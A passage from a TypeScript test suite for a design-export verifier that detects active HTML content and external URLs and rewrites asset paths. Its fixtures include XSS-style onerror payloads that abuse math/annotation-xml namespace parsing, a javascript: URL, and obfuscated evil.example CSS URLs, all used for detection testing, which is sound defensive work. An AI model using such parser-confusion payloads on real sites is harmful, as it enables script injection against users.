      const html = '<!DOCTYPE html><html><body>'
        + `<math><mtext><${child}><title><img src=x onerror="window.__x=4"></title></${child}></mtext></math>`
        + '</body></html>';
      expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
    }
  });

  it('applies RCDATA only to unprefixed title and textarea in HTML', () => {
    for (const tag of ['foo:title', 'foo:textarea']) {
      const html = '<!DOCTYPE html><html><body>'
        + `<${tag}><img src=x onerror="window.__x=12"></${tag}>`
        + '</body></html>';
      expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
    }
  });

  it('requires an exact decoded annotation-xml encoding without trim or escape decoding', () => {
    for (const encoding of ['text/html ', 'text\\/html']) {
      const html = '<!DOCTYPE html><html><body>'
        + `<math><annotation-xml encoding="${encoding}"><title><img src=x onerror="window.__x=3"></title></annotation-xml></math>`
        + '</body></html>';
      expect(findActiveHtmlContent(html).join('\n')).toMatch(/event handler onerror/);
    }
  });

  it('flags external URLs inside unreferenced shared SVG assets', () => {
    const sharedSvg = '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/a.png"/></svg>';
    const hash = createHash('sha1').update(sharedSvg).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${hash}.svg`]: sharedSvg,
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.globalErrors.join('\n'))
        .toContain(`external URL in shared asset ${hash}.svg: https://evil.example/a.png`);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('ignores markup-like text inside CSS strings and comments', () => {
    expect(findActiveHtmlContent('<style>.x::after{content:"<div>"}</style>')).toEqual([]);
    expect(findActiveHtmlContent('<style>/* <div> */ .x{}</style>')).toEqual([]);
  });

  it('does not rewrite comments or raw-text contents in rewriteAssetRefs', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<!-- <img src="assets/a.png"> -->
<script>const x = 'src="assets/a.png"';</script>
<textarea>src="assets/a.png"</textarea>
<img src="assets/a.png">`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).toContain('<!-- <img src="assets/a.png"> -->');
    expect(out).toContain(`<script>const x = 'src="assets/a.png"';</script>`);
    expect(out).toContain('<textarea>src="assets/a.png"</textarea>');
    expect(out).toContain(`<img src="${target}">`);
    for (const comment of ['<!-->', '<!--->', '<!-- x --!>']) {
      const shortForm = rewriteAssetRefs(`${comment}<img src="assets/a.png">`, 'a.png', target);
      expect(shortForm).toBe(`${comment}<img src="${target}">`);
    }
  });

  it('preserves literal marker text when rewriting protected segments', () => {
    const target = '../_shared/assets/111111111111.png';
    const marker = '\uE0000\uE001';
    const nestedMarker = '\uE000\uE0000\uE001';
    const html = `<script>${marker}${nestedMarker}</script>`
      + `<img title="${marker}${nestedMarker}" src="assets/a.png">`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).toContain(`<script>${marker}${nestedMarker}</script>`);
    expect(out).toContain(`title="${marker}${nestedMarker}"`);
    expect(out).toContain(`src="${target}"`);
  });

  it('keeps spaces in direct JSON asset paths', () => {
    expect(extractJsonSrcRefs({ icon: 'assets/a b.svg' })).toEqual([
      { ref: 'assets/a b.svg', kind: 'arkUIDSL asset' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ icon: 'assets/a b.svg' }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root).results.get('Screen1')!;
      expect(res.missing).toBe(1);
      expect(res.errors.join('\n')).toContain('missing file: assets/a b.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('detects external URLs after // in JSON string values', () => {
    const value = 'a // x y https://evil.example/a.png';
    expect(findExternalUrls(value)).toEqual(['https://evil.example/a.png']);
    expect(findExternalUrls('a // x y https://evil.example/a.png\nconst x = 1;'))
      .toEqual(['https://evil.example/a.png']);
    expect(findJsonExternalUrls({ src: value })).toEqual([
      { path: 'src', url: 'https://evil.example/a.png' },
    ]);
    const cleaned = cleanJsonExternalUrls({ src: value }, () => null);
    expect(cleaned.value).toEqual({});
    expect(cleaned.changes).toEqual([
      { path: 'src', url: 'https://evil.example/a.png', action: 'dropped' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ src: value }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('external URL in arkUIDSL.json: https://evil.example/a.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('ignores prose leading-slash and backslash JSON values', () => {
    expect(extractJsonSrcRefs({
      route: '/api/v1',
      path: 'C:\\Users\\demo',
      label: 'C:\\Users\\demo',
    })).toEqual([]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        route: '/api/v1',
        path: 'C:\\Users\\demo',
        label: 'C:\\Users\\demo',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const result = verifyBatchStatic(root).results.get('Screen1')!;
      expect(result.errors).toEqual([]);
      expect(result.missing).toBe(0);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('skips CSS comments and content strings in rewriteAssetRefs', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<style>
/* url(assets/a.png) */
.x::after{content:"url(assets/a.png)";}
.y::before{content:'src="assets/a.png"';}
.z{background:url(assets/a.png)}
</style>
<div style='content:"url(assets/a.png)";background:url(assets/a.png)'></div>
<img src="assets/a.png">`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).toContain('/* url(assets/a.png) */');
    expect(out).toContain('content:"url(assets/a.png)"');
    expect(out).toContain(`content:'src="assets/a.png"'`);
    expect(out).toContain(`background:url(${target})`);
    expect(out).toContain(`style='content:"url(assets/a.png)";background:url(${target})'`);
    expect(out).toContain(`<img src="${target}">`);
  });

  it('ignores CSS URL syntax inside quoted CSS strings', () => {
    expect(extractCssUrls('.x::after{content:"url(assets/a.png)"}')).toEqual([]);
    expect(extractCssUrls('.x{background:url("assets/a.png")}')).toEqual(['assets/a.png']);
    expect(extractCssUrls('.x{content:"@import \'assets/a.png\'";background:url(assets/b.png)}'))
      .toEqual(['assets/b.png']);
    expect(extractCssUrls('.x{content:"image-set(\'assets/a.png\' 1x)"}')).toEqual([]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><head><style>.x::after{content:"url(assets/missing.png)"}</style></head><body></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const result = verifyBatchStatic(root).results.get('Screen1')!;
      expect(result.missing).toBe(0);
      expect(result.errors).toEqual([]);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('does not rewrite text nodes, escaped markup, or nested quoted syntax', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<p>src="assets/a.png"</p>
<p>&lt;img src="assets/a.png"&gt;</p>
<div title='src="assets/a.png"'></div>
<div title="x" data-x="src=&quot;assets/a.png&quot;"></div>
<img src="assets/a.png">`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).toContain('<p>src="assets/a.png"</p>');
    expect(out).toContain('<p>&lt;img src="assets/a.png"&gt;</p>');
    expect(out).toContain(`<div title='src="assets/a.png"'></div>`);
    expect(out).toContain('<div title="x" data-x="src=&quot;assets/a.png&quot;"></div>');
    expect(out).toContain(`<img src="${target}">`);
  });

  it('preserves text nodes and escaped markup containing CSS URL syntax', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<p>url(assets/a.png)</p>
<p>image-set("assets/a.png" 1x)</p>
<p>@import "assets/a.png";</p>
<p>&lt;div style="background:url(assets/a.png)"&gt;&lt;/div&gt;</p>
<p>&lt;style&gt;@import "assets/a.png"; .x{background:image-set("assets/a.png" 1x)}&lt;/style&gt;</p>
<style>.x{background:url(assets/a.png)}</style>
<div style="background:url(assets/a.png)"></div>`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).toContain('<p>url(assets/a.png)</p>');
    expect(out).toContain('<p>image-set("assets/a.png" 1x)</p>');
    expect(out).toContain('<p>@import "assets/a.png";</p>');
    expect(out).toContain('<p>&lt;div style="background:url(assets/a.png)"&gt;&lt;/div&gt;</p>');
    expect(out).toContain('<p>&lt;style&gt;@import "assets/a.png"; .x{background:image-set("assets/a.png" 1x)}&lt;/style&gt;</p>');
    expect(out).toContain(`<style>.x{background:url(${target})}</style>`);
    expect(out).toContain(`<div style="background:url(${target})"></div>`);
  });

  it('provides direct helper coverage for CSS, URL, and image utilities', () => {
    expect(decodeHtmlEntities('&lt;a&gt;&#x2f;&amp;')).toBe('<a>/&');
    expect(findHtmlCommentEnd('<!-->x', 0)).toBe(5);
    expect(findHtmlCommentEnd('<!--->x', 0)).toBe(6);
    expect(findHtmlCommentEnd('<!-- a -->x', 0)).toBe(10);
    expect(findHtmlCommentEnd('<!-- x --!>y', 0)).toBe(11);
    expect(findHtmlCommentEnd('<!-- x', 0)).toBe(-1);
    expect(escapeHtmlAttribute('a&<>"\'')).toBe('a&amp;&lt;&gt;&quot;&#39;');
    expect(htmlLocalName('SVG:LinearGradient')).toBe('lineargradient');
    expect(htmlLocalName('DIV')).toBe('div');
    expect(decodeForScan('&#104;ttp://x &amp; \\u002f')).toBe('http://x & /');
    expect(stripCssComments('.a{/*x*/content:"/*y*/"}')).toBe('.a{ content:"/*y*/"}');
    expect(normalizeCssForScan('.a{/*x*/content:"\\2f"}')).toBe('.a{ content:"/"}');
    expect(normalizeUrlForScan(' \thttps://example.com/\nx \r')).toBe('https://example.com/x');
    expect(imageDimensions(png(12, 34))).toEqual([12, 34]);
    expect(imageDimensions(svg(8, 9))).toEqual([8, 9]);
    expect(imageDimensions(Buffer.from('bad'))).toBeNull();
    expect(parseSrcset('assets/a.png 1x, assets/b.png 2x')).toEqual(['assets/a.png', 'assets/b.png']);
    expect(isScreenDirName('_shared')).toBe(false);
    expect(isScreenDirName('.hidden')).toBe(false);
    expect(isScreenDirName('Screen1')).toBe(true);
    expect(pngDimensions(verifyPng(10, 20))).toEqual({ width: 10, height: 20 });
    expect(pngDimensions(Buffer.alloc(33))).toBeNull();
  });

  it('provides direct helper coverage for tag, JSON, and CSS rewrite utilities', () => {
    const parsed = parseTagAttributes('<img src = "a.png" data-x=\'b\' disabled/>', 4);
    expect(parsed.attrs.map((attr) => attr.name)).toEqual(['src', 'data-x', 'disabled']);
    expect(parsed.attrs.map((attr) => attr.rawValue)).toEqual(['a.png', 'b', null]);
    expect(parsed.attrs.map((attr) => attr.quote)).toEqual(['"', "'", '']);
    expect(parsed.selfClosing).toBe(true);
    expect(findJsonStringExternalUrls('x https://a.example/x.png y', 'note')).toEqual([]);
    expect(findJsonStringExternalUrls('x https://a.example/x.png y', 'backgroundImage'))
      .toEqual(['https://a.example/x.png']);
    expect(findJsonStringExternalUrls(
      'assets/a.png 1x, https://b.example/b.png 2x',
      'srcset',
    )).toEqual(['https://b.example/b.png']);
    expect(normalizeCssFunctionNames('.a{background:u\\72 l(assets/a.png)}'))
      .toBe('.a{background:url(assets/a.png)}');
    expect(normalizeCssFunctionNames('.a{content:"u\\72 l(x)"}'))
      .toBe('.a{content:"u\\72 l(x)"}');
    expect(rewriteCssImageSetRefs(
      'background:image-set("assets/a.png" 1x)',
      'assets/a.png',
      '../_shared/assets/x.png',
    )).toBe('background:image-set("../_shared/assets/x.png" 1x)');
    const rewriteToken = (token: string) => (token === 'a' ? 'X' : token);
    expect(rewriteWhitespaceList('a b&amp;c\t a', rewriteToken)).toBe('X b&amp;c\t X');
    expect(rewriteWhitespaceList('a&#32;b', rewriteToken)).toBe('X&#32;b');
    const rewriteSrc = (token: string) => (token === 'assets/a.png' ? 'X' : token);
    expect(rewriteSrcsetValue('assets/a.png 1x, assets/b.png 2x', rewriteSrc))
      .toBe('X 1x, assets/b.png 2x');
    expect(rewriteSrcsetValue('data:image/png;base64,abc 1x, assets/a.png 2x', rewriteSrc))
      .toBe('data:image/png;base64,abc 1x, X 2x');
  });

  it('detects custom-property string URLs hidden by quoted line-comment syntax', () => {
    const styleAttr = `<div style="--a: ' //2130706433'; --y: 'https://evil.example/x.png'; background-image:image-set(var(--y) 1x)">x</div>`;
    const styleBlock = `<style>div{--a: ' //2130706433'; --y: 'https://evil.example/x.png'; background-image:image-set(var(--y) 1x)}</style>`;
    expect(findExternalUrls(styleAttr)).toEqual(['//2130706433', 'https://evil.example/x.png']);
    expect(verifyFindExternalUrls(styleBlock)).toEqual(['//2130706433', 'https://evil.example/x.png']);
    expect(findActiveHtmlContent(styleBlock).join('\n')).toMatch(/disallowed URL in CSS/);
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const fixed = applyHtmlFixes(`<!DOCTYPE html><html><body>${styleAttr}${styleBlock}</body></html>`, opts);
    expect(fixed).not.toContain('2130706433');
    expect(fixed).not.toContain('evil.example');
    expect(findExternalUrls(fixed)).toEqual([]);
    expect(findActiveHtmlContent(fixed)).toEqual([]);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body>${styleAttr}</body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/external URL in index\.html: https:\/\/evil\.example\/x\.png/);
      expect(errors).toMatch(/disallowed URL in CSS/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });


  it('keeps JSON text and metadata free of CSS and external URL rewrites', () => {
    const target = '../_shared/assets/111111111111.png';
    const textValue = 'url(assets/a.png) @import "assets/a.png" image-set("assets/a.png" 1x)';
    const input = {
      content: textValue,
      name: 'https://example.com/docs',
      meta: { note: 'url(assets/missing.png)' },
      backgroundImage: 'image-set("assets/a.png" 1x)',
      style: '@import "assets/a.png";background:url(assets/a.png)',
    };
    expect(extractJsonSrcRefs(input)).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL url' },
      { ref: 'assets/a.png', kind: 'arkUIDSL url' },
      { ref: 'assets/a.png', kind: 'arkUIDSL url' },
    ]);
    expect(findJsonExternalUrls({
      content: 'https://example.com/docs',
      name: 'https://example.com/page',
      backgroundImage: 'https://cdn.example/bg.png',
    })).toEqual([{ path: 'backgroundImage', url: 'https://cdn.example/bg.png' }]);
    const cleaned = cleanJsonExternalUrls({
      content: 'see https://example.com/docs',
      name: 'https://example.com/name',
      backgroundImage: 'https://cdn.example/bg.png',
    }, (name) => `../_shared/assets/${name}`);
    expect(cleaned.value).toEqual({
      content: 'see https://example.com/docs',
      name: 'https://example.com/name',
      backgroundImage: '../_shared/assets/bg.png',
    });
    expect(cleaned.changes).toEqual([
      { path: 'backgroundImage', url: 'https://cdn.example/bg.png', action: 'rewritten', target: '../_shared/assets/bg.png' },
    ]);
    const rawJson = JSON.stringify(input);
    expect(rawJson).toContain('\\"');
    const output = rewriteAssetRefs(rawJson, 'a.png', target);
    const parsed = JSON.parse(output);
    expect(parsed.content).toBe(textValue);
    expect(parsed.name).toBe('https://example.com/docs');
    expect(parsed.meta.note).toBe('url(assets/missing.png)');
    expect(parsed.backgroundImage).toBe(`image-set("${target}" 1x)`);
    expect(parsed.style).toBe(`@import "${target}";background:url(${target})`);
  });

  it('limits HTML CSS reference extraction to CSS value attributes', () => {
    const html = '<div title="url(assets/missing.png) image-set(assets/missing2.png 1x)" '
      + 'data-note="@import assets/missing3.png" style="background:url(assets/a.png)"></div>';
    expect(extractHtmlRefs(html)).toEqual([
      { ref: 'assets/a.png', kind: 'div style url' },
    ]);
    expect(extractHtmlRefs('<img title="url(assets/missing.png)" src="assets/a.png">'))
      .toEqual([{ ref: 'assets/a.png', kind: 'img src' }]);
    expect(findActiveHtmlContent('<div title="url(javascript:alert(1))"></div>')).toEqual([]);
  });

  it('closes quoted style attributes at the first matching quote', () => {
    const target = '../_shared/assets/111111111111.png';
    expect(rewriteAssetRefs(
      '<div style="background:url(assets/a.png)"title="assets/a.png"></div>',
      'a.png',
      target,
    )).toBe(`<div style="background:url(${target})"title="assets/a.png"></div>`);
    expect(rewriteAssetRefs(
      "<div style='background:url(assets/a.png)'title='assets/a.png'></div>",
      'a.png',
      target,
    )).toBe(`<div style='background:url(${target})'title='assets/a.png'></div>`);
  });

  it('preserves JSON text URLs while importing and verifying', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const json = JSON.stringify({
        content: 'url(assets/missing.png) @import "assets/missing.png" image-set("assets/missing.png" 1x)',
        name: 'https://example.com/docs',
        styles: { backgroundImage: 'url(assets/a.svg)' },
      });
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: '<!DOCTYPE html><html><body></body></html>' },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: json },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: svg(4, 4) },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outJson = JSON.parse(readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8'));
      expect(outJson.content).toBe('url(assets/missing.png) @import "assets/missing.png" image-set("assets/missing.png" 1x)');
      expect(outJson.name).toBe('https://example.com/docs');
      expect(outJson.styles.backgroundImage).toMatch(/url\("\.\.\/_shared\/assets\/[0-9a-f]{12}\.svg"\)/);
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });
});
